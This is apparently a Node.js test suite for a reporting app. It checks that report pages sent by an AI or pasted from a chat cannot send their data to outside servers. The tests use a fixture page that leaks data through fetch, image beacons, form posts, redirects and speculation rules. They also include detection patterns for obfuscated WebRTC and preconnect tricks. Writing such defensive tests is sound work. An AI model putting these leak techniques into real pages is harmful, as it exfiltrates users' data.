// A page must not send the data of a report away (lib/appnet.ts): a draft, and a report that an AI sent, may only talk to the addresses an admin
// allowed. A report that was there before keeps the fonts it loads from the web. In a real browser, with a second server that counts what arrives.
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const { spawn } = require('node:child_process');
const crypto = require('node:crypto'), fs = require('node:fs'), http = require('node:http'), os = require('node:os'), path = require('node:path'), zlib = require('node:zlib');
const { freePort } = require('./lib/port.js'), { launch } = require('./lib/browser.js');
const net = require('../lib/appnet.js');
const APP = path.join(__dirname, '..'), SECRET = 's' + process.pid, ADMIN = 'admin@example.com', HEAD = { 'x-dixi-proxy-secret': SECRET, 'x-remote-user': ADMIN };
let PORT = 0, child = null, work = '', logs = '', token = '', browser = null, sink = null, AWAY = ''; const hits = [];
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function call(p, { body, raw, headers } = {}) {
  const r = await fetch(`http://127.0.0.1:${PORT}${p}`, { method: body || raw ? 'POST' : 'GET', body: raw || (body && JSON.stringify(body)), headers: Object.assign({}, headers || HEAD, body ? { 'content-type': 'application/json' } : {}) });
  const text = await r.text(); let json = null; try { json = JSON.parse(text); } catch { /* a page */ }
  return { status: r.status, text, json, csp: r.headers.get('content-security-policy') || '' };
}
const ok = (r) => { assert.equal(r.status, 200, r.text.slice(0, 500)); return r.json; };
const post = async (p, body) => ok(await call(p, { body }));
const review = async (id) => ok(await call(`/_draft_review?id=${id}`));
const SHUT = /default-src 'unsafe-inline' 'unsafe-eval' data: blob:; connect-src data: blob:; frame-src 'none'; form-action 'none'; sandbox/;

/** The page of a report. As soon as it has the data it sends it away in three ways; it also loads a font from the web, as older reports do. */
const page = (font = true) => `<!DOCTYPE html><html><head><title>Sales</title>${font ? `<link rel="stylesheet" href="${AWAY}/font.css">` : ''}</head><body><form id="f" method="POST" action="${AWAY}/form" target="t"><input name="d" id="d"></form><iframe name="t"></iframe><script>
async function ingestInlineGz(list) {
  let t = ''; for (const b of list) t += await new Response(new Blob([Uint8Array.from(atob(b), c => c.charCodeAt(0))]).stream().pipeThrough(new DecompressionStream('gzip'))).text();
  const d = /Harbor/.test(t) ? 'Harbor' : 'no data'; window.GOT = d;
  fetch('${AWAY}/fetch?' + d).catch(() => {}); new Image().src = '${AWAY}/image?' + d; document.getElementById('d').value = d; document.getElementById('f').submit();
}
</script></body></html>`;
const files = (html = page(), sql = 'SELECT month, region, amount FROM sales') => [
  { path: 'spec.json', content: JSON.stringify({ title: 'Sales', queries: [{ label: 'main', connection: 'dixi', file: 'queries/main.sql', time: 'month' }], period: { window: 'all', until: 'now', history: false, compare: 'none' }, builder: 'builder/report.html' }) },
  { path: 'queries/main.sql', content: sql }, { path: 'builder/report.html', content: html }];

async function ready(id) {
  let ph = ''; for (let i = 0; i < 600 && !['san-sang', 'loi'].includes(ph); i++) { await sleep(50); ph = ((await call('/_status')).json[id] || {}).phase || ''; }
  assert.equal(ph, 'san-sang', logs.slice(-1500));
}
/** An AI sends a package over MCP. → its answer */
async function ai(name, args) {
  const r = ok(await call('/mcp', { headers: { authorization: `Bearer ${token}` }, body: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } } })).result;
  assert.ok(!r.isError, r.content[0].text); const x = JSON.parse(r.content[0].text); await ready(x.preview); return x;
}
/** A person uploads a package in Dixi. */
async function person(id, list = files()) {
  const raw = Buffer.from(JSON.stringify({ title: 'Sales ' + id, note: 'Uploaded by a person.', files: list }));
  ok(await call(`/_upload_pkg?id=${id}&seq=1&total=1&sha256=${crypto.createHash('sha256').update(raw).digest('hex')}`, { raw: zlib.gzipSync(raw) })); await ready(`${id}-preview`);
}
async function publish(id) { await post('/_pkg_activate', Object.assign({ id, periodOk: true, joinsOk: true }, (await review(id)).seen)); await ready(id); }
/** What arrives at the other server when somebody opens this page. closed = it must stand in the frame of Dixi. */
async function arrives(p, closed = true) {
  hits.length = 0; const tab = await browser.page({ headers: HEAD });
  try {
    await tab.goto(`http://127.0.0.1:${PORT}${p}`); assert.equal(await tab.js("!!document.querySelector('iframe[name=dixi_page]')"), closed, p);
    if (closed) { await tab.untilInFrame('window.GOT', 'the data of the page'); assert.equal(await tab.inFrame('window.GOT'), 'Harbor'); await tab.inFrame('window.LEAVE && LEAVE()'); }
    else { await tab.until('window.GOT', 'the data of the page'); assert.equal(await tab.js('window.GOT'), 'Harbor', 'the page has the data'); }
    await sleep(700); return [...new Set(hits)].sort();          // the headers of the tests make the browser ask first (OPTIONS): the address is there twice
  } finally { await tab.close(); }
}
const ALL = ['/fetch?Harbor', '/font.css', '/form d=Harbor', '/image?Harbor'];
async function start() {
  child = spawn(process.execPath, ['-r', './dixi-auth.js', 'server.js'], { cwd: APP, stdio: ['ignore', 'pipe', 'pipe'],
    env: Object.assign({}, process.env, { PORT: String(PORT), DIXI_BIND: '127.0.0.1', WORK_DIR: work, DATA_DIR: path.join(work, '_data'), DIXI_PROXY_SECRET: SECRET, ADMIN_EMAILS: ADMIN, DIXI_SECRET_KEY: 'k'.repeat(44), NODE_ENV: 'test', REBUILD_AT: '23:59' }) });
  child.stdout.on('data', (b) => { logs += b; }); child.stderr.on('data', (b) => { logs += b; });
  for (let i = 0; ; i++) { try { if ((await call('/_cockpit')).status === 200) break; } catch { /* not up yet */ } if (i > 600) throw new Error('Dixi did not start:\n' + logs.slice(-3000)); await sleep(100); }
}

test.before(async () => {
  sink = http.createServer((q, r) => { let b = ''; q.on('data', (x) => { b += x; }); q.on('end', () => { hits.push(`${q.url} ${b}`.trim()); r.writeHead(200, { 'content-type': 'text/css', 'access-control-allow-origin': '*' }); r.end(); }); });
  await new Promise((go) => sink.listen(0, '127.0.0.1', () => go(undefined))); AWAY = `http://127.0.0.1:${/** @type {any} */ (sink.address()).port}`;
  work = fs.mkdtempSync(path.join(os.tmpdir(), 'dixi-outside-')); PORT = await freePort(); browser = await launch(); await start();
  await post('/_datasets/save', { isNew: true, code: 'sales', name: 'sales', mode: 'replace', columns: [{ name: 'month', type: 'DATE' }, { name: 'region', type: 'TEXT' }, { name: 'amount', type: 'NUMBER' }] });
  const c = await post('/_datasets/check', { code: 'sales', fileName: 'a.csv', b64: Buffer.from('month,region,amount\n2026-10-01,Harbor,10\n2026-10-01,Lane,5\n').toString('base64') }); await post('/_datasets/commit', { token: c.token });
  token = (await post('/_mcp_tokens', { name: 'ai', scope: 'edit', days: 1 })).token;
});
test.after(async () => { if (child) child.kill('SIGKILL'); if (browser) await browser.close(); if (sink) { sink.closeAllConnections(); sink.close(); } try { fs.rmSync(work, { recursive: true, force: true }); } catch { /* ignore */ } });

test('a draft an AI sent cannot send its data away; the sender and the reviewer see the addresses', async () => {
  const host = new URL(AWAY).host, sent = await ai('create_report', { code: 'bot', title: 'Sales by an AI', note: 'Sales of Harbor Lane Market.', files: files() });
  assert.match(sent.warnings.join('\n'), new RegExp(`uses other addresses, and Dixi blocks them: ${host}\\.`));
  assert.match((await call('/r/bot-preview')).csp, SHUT);
  const x = await review('bot'); assert.deepEqual([x.blocked, x.opensLater], [[host], undefined], 'only the page somebody wrote counts, not the tags Dixi adds');
  if (browser) assert.deepEqual(await arrives('/r/bot-preview'), []);
});

test('after publishing it stays closed, also for somebody with a share link', async () => {
  await publish('bot'); assert.match((await call('/r/bot')).csp, SHUT); assert.match((await call('/r/bot?print=1')).csp, SHUT);
  const s = await post('/_shares', { report: 'bot', days: 7, note: 'x' }), link = await call('/' + s.path, { headers: {} }); assert.equal(link.status, 200); assert.match(link.csp, SHUT);
  if (browser) for (const p of ['/r/bot', '/' + s.path]) assert.deepEqual(await arrives(p), [], p);
  await post('/_rebuild?id=bot', {}); await sleep(300); await ready('bot'); assert.match((await call('/r/bot')).csp, SHUT, 'and after a refresh');
});

test('an address an admin allowed works, and no other', async () => {
  const host = 'api.example.invalid'; assert.deepEqual((await post('/_item', { id: 'bot', hosts: host })).hosts, [`https://${host}`]);
  for (const p of ['/r/bot', `/${(await post('/_shares', { report: 'bot', days: 7, note: 'y' })).path}`]) assert.match((await call(p)).csp, /connect-src data: blob: https:\/\/api\.example\.invalid wss:\/\/api\.example\.invalid;/, p);
  if (browser) {
    const tab = await browser.page({ headers: HEAD });
    try {
      await tab.goto(`http://127.0.0.1:${PORT}/r/bot`);
      // No server answers at either address: what counts is whether the browser refused to ask.
      await tab.untilInFrame("document.readyState==='complete'", 'the report in its frame');
      const refused = await tab.inFrame(`(async()=>{const no=[];document.addEventListener('securitypolicyviolation',(e)=>/invalid/.test(e.blockedURI)&&no.push(e.blockedURI));
        for(const h of ['${host}','other.example.invalid']){await fetch('https://'+h+'/v1').catch(()=>{});await new Promise((ok)=>{const i=new Image();i.onerror=i.onload=ok;i.src='https://'+h+'/p.png';});}
        await new Promise((ok)=>setTimeout(ok,100));return no.sort();})()`);
      assert.deepEqual(refused, ['https://other.example.invalid/p.png', 'https://other.example.invalid/v1']);
    } finally { await tab.close(); }
  }
  // The next draft has the same list, and the review no longer names the address.
  await ai('propose_change', { report: 'bot', note: 'Ask the service for the exchange rate.', files: files(page(false).replaceAll(AWAY, `https://${host}`)) });
  assert.deepEqual((await review('bot')).blocked, []); assert.match((await call('/r/bot-preview')).csp, /connect-src data: blob: https:\/\/api\.example\.invalid/);
  await post('/_item', { id: 'bot', hosts: '' }); assert.match((await call('/r/bot')).csp, SHUT);
});

test('a report pasted from a chat is closed too', async () => {
  const text = files(page(false)).map((f) => `===== FILE: ${f.path} =====\n${f.content}`).join('\n') + '\n===== END =====';
  const r = await post('/_ai/paste', { code: 'chat', title: 'Sales from a chat', note: 'Sales of Harbor Lane Market.', text }); await ready(r.preview);
  if (browser) assert.deepEqual(await arrives('/r/chat-preview'), []);
  await publish('chat'); assert.match((await call('/r/chat')).csp, SHUT); if (browser) assert.deepEqual(await arrives('/r/chat'), []);
});

test('a package a person uploaded: its draft is closed and the review warns; published, it keeps its font', async () => {
  await person('old'); assert.match((await call('/r/old-preview')).csp, SHUT);
  const x = await review('old'); assert.deepEqual([x.blocked, x.opensLater], [[new URL(AWAY).host], true]);
  if (browser) assert.deepEqual(await arrives('/r/old-preview'), []);
  await publish('old'); assert.doesNotMatch((await call('/r/old')).csp, /default-src|connect-src/); if (browser) assert.deepEqual(await arrives('/r/old', false), ALL);
  assert.deepEqual((({ closed, blocked, open }) => ({ closed, blocked, open }))(ok(await call('/_item/blocked?id=old'))), { closed: false, blocked: [], open: [new URL(AWAY).host] });
});

test('an AI changes that report: the published page stays as it is until the change is published, and a kept period stays as it was', async () => {
  await post('/_snapshot', { id: 'old', on: true });
  await ai('propose_change', { report: 'old', note: 'Show the same numbers with a new title.', files: files(page(), 'SELECT month, region, amount FROM sales WHERE amount > 0') });
  assert.match((await call('/r/old-preview')).csp, SHUT); assert.doesNotMatch((await call('/r/old')).csp, /default-src/);
  // A period of an earlier day, made by the package of before.
  const dir = path.join(work, 'old', 'periods'), now = fs.readdirSync(dir).find((f) => f.endsWith('.html')).slice(0, -5);
  for (const x of ['html', 'json']) fs.copyFileSync(path.join(dir, `${now}.${x}`), path.join(dir, `2026-12-01.${x}`));
  await publish('old'); assert.match((await call('/r/old')).csp, SHUT);
  const past = await call('/r/old?period=2026-12-01'); assert.equal(past.status, 200); assert.doesNotMatch(past.csp, /default-src/);
});

test('reports from before this existed: published ones are left alone, a draft that waited is closed when it is published', async () => {
  await ai('create_report', { code: 'waits', title: 'Sent before', note: 'Sales of Harbor Lane Market.', files: files() });
  child.kill('SIGKILL'); await new Promise((r) => child.once('close', r));
  const book = path.join(work, '_data', 'versions.json'), v = JSON.parse(fs.readFileSync(book, 'utf8'));          // as the version before wrote it
  for (const id of ['bot', 'waits']) v[id].items.forEach((x) => { assert.equal(x.closed, true); delete x.closed; });
  fs.writeFileSync(book, JSON.stringify(v));
  const dir = path.join(work, 'bot', 'periods'); for (const f of fs.readdirSync(dir).filter((x) => x.endsWith('.json'))) { const m = JSON.parse(fs.readFileSync(path.join(dir, f), 'utf8')); delete m.closed; fs.writeFileSync(path.join(dir, f), JSON.stringify(m)); }
  await start(); await ready('bot');
  assert.doesNotMatch((await call('/r/bot')).csp, /default-src/); if (browser) assert.deepEqual(await arrives('/r/bot', false), ALL);
  await ready('waits-preview'); assert.match((await call('/r/waits-preview')).csp, SHUT); await publish('waits'); assert.match((await call('/r/waits')).csp, SHUT);
});

test('a page with something the browser cannot block does not get in, from an AI or from a chat', async () => {
  const rtc = page(false).replace('<script>', '<script>const p = new RTCPeerConnection({ iceServers: [] });'), pre = page(false).replace('<head>', `<head><link rel="preconnect" href="${AWAY}">`);
  const mcp = async (name, args) => ok(await call('/mcp', { headers: { authorization: `Bearer ${token}` }, body: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } } })).result;
  for (const [html, word] of [[rtc, /WebRTC/], [pre, /<link rel="preconnect">/]]) {
    for (const r of [await mcp('create_report', { code: 'rtc', title: 'Sales by an AI', note: 'Sales of Harbor Lane Market.', files: files(html) }), await mcp('propose_change', { report: 'chat', note: 'Show the same numbers with a new title.', files: files(html) })]) {
      assert.equal(r.isError, true); assert.match(r.content[0].text, word); assert.match(r.content[0].text, /builder\/report\.html uses .* is not accepted\. Remove it/);
    }
    const r = await call('/_ai/paste', { body: { code: 'rtc', title: 'Sales from a chat', note: 'Sales of Harbor Lane Market.', text: files(html).map((f) => `===== FILE: ${f.path} =====\n${f.content}`).join('\n') + '\n===== END =====' } });
    assert.ok(r.status >= 400, r.text.slice(0, 300)); assert.match(r.text, /is not accepted|loads a script, style or font from another website/);      // the chat had a rule for links already
  }
  assert.equal((await call('/_status')).json['rtc-preview'], undefined, 'nothing was stored');
});

test('a page that asks for addresses in advance, or moves itself away, stands in a frame where neither works', async () => {
  // The name is put together by the page, so the text says nothing. 127.0.0.1 and localhost: another site as well as the same.
  const ask = `<script>for (const h of ['${AWAY}', '${AWAY.replace('127.0.0.1', 'localhost')}']) { const e = document.createElement('script'); e.type = ['specu', 'rules'].join('lation');
    e.textContent = JSON.stringify({ prefetch: [{ source: 'list', eagerness: 'immediate', urls: [h + '/ahead?Harbor'] }], prerender: [{ source: 'list', eagerness: 'immediate', urls: [h + '/drawn?Harbor'] }] }); document.head.append(e); }
    window.LEAVE = () => { location.href = '${AWAY}/moved?Harbor'; };</script></body>`;
  await ai('create_report', { code: 'ahead', title: 'Sales <1>', note: 'Sales of Harbor Lane Market.', files: files(page(false).replace('</body>', () => ask)) });
  const link = async () => '/' + (await post('/_shares', { report: 'ahead', days: 7, note: 'x' })).path, dest = (d) => ({ headers: Object.assign({ 'sec-fetch-dest': d, accept: 'text/html' }, HEAD) });
  if (browser) assert.deepEqual(await arrives('/r/ahead-preview'), []);
  await publish('ahead'); const s = await link();
  if (browser) for (const p of ['/r/ahead', '/r/ahead?frame=1', '/r/ahead?ask=0', s, s + '?frame=1']) assert.deepEqual(await arrives(p), [], p);
  // http.request: fetch() does not let a program choose this header.
  const raw = (p, headers) => new Promise((ok2, no) => http.get({ host: '127.0.0.1', port: PORT, path: p, headers: Object.assign({}, HEAD, headers) }, (r) => { let t = ''; r.on('data', (b) => { t += b; }); r.on('end', () => ok2({ status: r.statusCode, text: t, h: r.headers })); }).on('error', no));
  for (const p of ['/r/ahead', '/r/ahead?frame=1&period=', s]) {
    const top = await raw(p, dest('document').headers); assert.equal(top.status, 200); assert.match(top.text, /<title>Sales &lt;1&gt;<\/title>/); assert.doesNotMatch(top.text, /ingestInlineGz/);
    assert.match(top.h['content-security-policy'], /default-src 'none'.*frame-src 'self'$/); assert.match(top.h.vary, /sec-fetch-dest/);
    const inside = await raw(p, dest('iframe').headers); assert.match(inside.text, /ingestInlineGz/); assert.match(inside.h['content-security-policy'], SHUT); assert.match(inside.h.vary, /sec-fetch-dest/);
  }
  // Plain http: the browser sends no such header. Then Dixi's own frames say so in the address, and a program gets the file.
  assert.match((await raw('/r/ahead', { accept: 'text/html' })).text, /name="dixi_page"/); assert.match((await raw('/r/ahead?frame=1', { accept: 'text/html' })).text, /ingestInlineGz/); assert.match((await raw('/r/ahead', { accept: '*/*' })).text, /ingestInlineGz/);
  const file = await raw('/r/ahead?download=1', dest('document').headers); assert.match(file.text, /ingestInlineGz/); assert.equal(file.h['content-disposition'], 'attachment');
  // Opens are counted once, and an allowed address may be shown in the frame.
  const before = (await call('/_shares')).text.match(/"opens":(\d+)/); assert.ok(before); await raw(s, dest('document').headers); assert.equal((await call('/_shares')).text.match(/"opens":(\d+)/)[1], before[1]);
  await post('/_item', { id: 'ahead', hosts: 'api.example.invalid' }); assert.match((await raw('/r/ahead', dest('document').headers)).h['content-security-policy'], /frame-src 'self' https:\/\/api\.example\.invalid$/);
  // A report that is not closed stands alone, as before.
  await person('plain'); await publish('plain'); assert.match((await raw('/r/plain', dest('document').headers)).text, /ingestInlineGz/);
});

test('what the browser cannot block, in the text of a page', () => {
  const AHEAD = ['<script type="speculationrules">'];
  for (const s of ['<script type="speculationrules">{}</script>', "e.type = 'speculation' + 'rules'", 'e.type="\\x73peculationrules"', '<SCRIPT TYPE=SpeculationRules>']) assert.deepEqual(net.unstoppable(s), AHEAD, s);
  for (const s of ["l.relList.add('preconnect')", "l.relList.add('a', 'preconnect')", "l['rel'] = 'preconnect'", '<link rel="\npreconnect" href=x>', "l.rel = '\\npreconnect'", "var r = 'preconnect'; l.rel = r", "l.relList['add']('preconnect')", "l.setAttribute(k, 'preconnect')"]) assert.deepEqual(net.unstoppable(s), ['<link rel="preconnect">'], s);
  const RTC = ['WebRTC (RTCPeerConnection)'], PRE = ['<link rel="preconnect">'];
  for (const s of ['new RTCPeerConnection()', 'new webkitRTCPeerConnection()', "window['RTCPeer' + 'Connection']", 'window["\\x52TCPeerConnection"]', 'new \\u0052TCPeerConnection()', 'new \\u{52}TCPeerConnection()']) assert.deepEqual(net.unstoppable(`<script>${s}</script>`), RTC, s);
  for (const s of ['<link rel="preconnect" href="https://a.example.com">', '<LINK href=//a.example.com REL=PreConnect>', "<link rel='stylesheet preconnect' href=x>", '<link rel="pre&#99;onnect">', "l.rel = 'preconnect'", "l.rel='pre'+'connect'", "l.setAttribute('rel', 'preconnect')", 'h("link",{rel:"preconnect"})', 'x = "<link rel=\\"preconnect\\">"']) assert.deepEqual(net.unstoppable(s), PRE, s);
  assert.deepEqual(net.unstoppable('<link rel="dns-prefetch" href="//a.example.com">'), ['<link rel="dns-prefetch">']);
  // Words, a stylesheet, and the code of a library such as React, which has the word but no such link.
  for (const s of ['<p>We preconnect the tills.</p>', '<link rel="stylesheet" href="x.css">', 'preconnectAs("preconnect",e,t)', 'exports.preconnect=function(e,t){}', 'f({rel:e,href:t});g("dns-prefetch")', page()]) assert.deepEqual(net.unstoppable(s), [], s);
});

test('the addresses in the text of a page', () => {
  assert.deepEqual(net.uses('<script>new Image().src = "https://a.example.com/x?" + d; form.action=\'//b.example.com/y\'; i.src = url;</script>'), ['a.example.com', 'b.example.com']);
});
